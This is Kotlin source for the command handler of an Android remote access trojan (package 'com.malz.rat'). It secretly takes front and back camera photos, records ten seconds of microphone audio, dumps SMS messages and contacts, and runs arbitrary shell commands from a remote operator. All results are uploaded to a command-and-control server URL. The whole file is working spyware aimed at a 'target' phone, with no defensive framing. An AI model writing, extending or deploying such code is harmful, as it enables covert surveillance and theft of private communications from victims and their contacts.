package com.malz.rat

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.BitmapFactory
import android.media.MediaRecorder
import android.os.Build
import android.os.Environment
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.core.content.ContextCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import kotlin.concurrent.thread

class CommandHandler(
    private val context: Context,
    private val deviceId: String,
    private val cmdId: Int,
    private val client: OkHttpClient
) {
    fun execute(cmd: String) {
        thread {
            try {
                when {
                    cmd == "camera_front" -> takePhoto(1)
                    cmd == "camera_back" -> takePhoto(0)
                    cmd == "mic_10s" -> recordMic()
                    cmd == "sms" -> readSms()
                    cmd == "contacts" -> readContacts()
                    else -> runShell(cmd)
                }
            } catch (e: Exception) {
                sendResult("Error Command: ${e.message}")
            }
        }
    }

    private fun runShell(cmd: String) {
        try {
            val process = Runtime.getRuntime().exec(cmd)
            val output = process.inputStream.bufferedReader().readText()
            if (output.isBlank()) sendResult("Shell executed (no output)")
            else sendResult(output)
        } catch (e: Exception) { sendResult("Shell error: ${e.message}") }
    }

    private fun readSms() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin SMS ditolak di HP target."); return
        }
        try {
            val cursor = context.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
            val list = JSONArray()
            cursor?.use {
                while (it.moveToNext()) {
                    val obj = JSONObject()
                    obj.put("address", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)))
                    obj.put("body", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)))
                    list.put(obj)
                }
            }
            if (list.length() == 0) sendResult("Tidak ada SMS.")
            else sendResult(list.toString(2))
        } catch (e: Exception) { sendResult("SMS error: ${e.message}") }
    }

    private fun readContacts() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin kontak ditolak di HP target."); return
        }
        try {
            val cursor = context.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            val list = JSONArray()
            cursor?.use {
                while (it.moveToNext()) {
                    val obj = JSONObject()
                    obj.put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                    obj.put("phone", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
                    list.put(obj)
                }
            }
            if (list.length() == 0) sendResult("Tidak ada kontak.")
            else sendResult(list.toString(2))
        } catch (e: Exception) { sendResult("Kontak error: ${e.message}") }
    }

    private fun takePhoto(cameraId: Int) {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin kamera ditolak."); return
        }
        try {
            val camera = android.hardware.Camera.open(cameraId)
            camera.startPreview()
            Thread.sleep(800)
            camera.takePicture(null, null) { data, _ ->
                try {
                    val bmp = BitmapFactory.decodeByteArray(data, 0, data.size)
                    val bos = ByteArrayOutputStream()
                    bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 80, bos)
                    camera.release()
                    sendFile(bos.toByteArray(), "jpg")
                } catch (e: Exception) {
                    sendResult("Photo error: ${e.message}")
                }
            }
        } catch (e: Exception) { sendResult("Camera error: ${e.message}") }
    }

    private fun recordMic() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin mic ditolak."); return
        }
        val file = File(context.cacheDir, "mic_$cmdId.3gp")
        val recorder = MediaRecorder()
        recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
        recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
        recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
        recorder.setOutputFile(file.absolutePath)
        try {
            recorder.prepare(); recorder.start()
            Thread.sleep(10000)
            recorder.stop(); recorder.release()
            sendFile(file.readBytes(), "3gp")
            file.delete()
        } catch (e: Exception) { 
            sendResult("Mic error: ${e.message}") 
            try { recorder.release() } catch (ex: Exception) {}
        }
    }

    private fun sendFile(bytes: ByteArray, ext: String) {
        val body = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("command_id", cmdId.toString())
            .addFormDataPart("device_id", deviceId)
            .addFormDataPart("file", "file.$ext", bytes.toRequestBody("application/octet-stream".toMediaType()))
            .build()
        val req = Request.Builder().url(BuildConfig.SERVER_URL + "/api/device/result").post(body).build()
        try { client.newCall(req).execute().close() } catch (e: Exception) {
            // Fallback kalo upload gagal, kirim teks
            sendResult("Gagal upload file: ${e.message}")
        }
    }

    private fun sendResult(output: String) {
        val json = JSONObject().apply {
            put("command_id", cmdId)
            put("device_id", deviceId)
            put("output", output)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url(BuildConfig.SERVER_URL + "/api/device/result").post(body).build()
        try { client.newCall(req).execute().close() } catch (e: Exception) {}
    }
}
